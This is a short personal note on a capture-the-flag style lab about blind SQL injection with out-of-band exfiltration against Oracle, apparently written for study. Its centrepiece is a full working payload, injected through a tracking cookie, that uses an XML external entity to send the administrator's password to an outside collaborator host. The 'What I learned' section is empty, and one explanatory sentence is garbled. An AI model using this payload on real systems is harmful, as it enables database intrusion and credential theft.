---
topic: SQL injection
level: Practitioner
time_spent: 20 min
date: 30th Nov ,2026
Database type: Oracle
---
**Vulnerability:** 
This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.

**Payload:**
```
' ||(SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'east9d1durie4xo7wl3dpt87hynqbgz5.oastify.com"> %remote;]>'),'/l') FROM dual)--
```

- A before this gives us the internal server error due to the character limit so we encode it.

![](Blind%20SQL%20injection%20with%20out-of-band%20data%20exfiltration.md_Attachments/-20261130.png)
**What I learned:**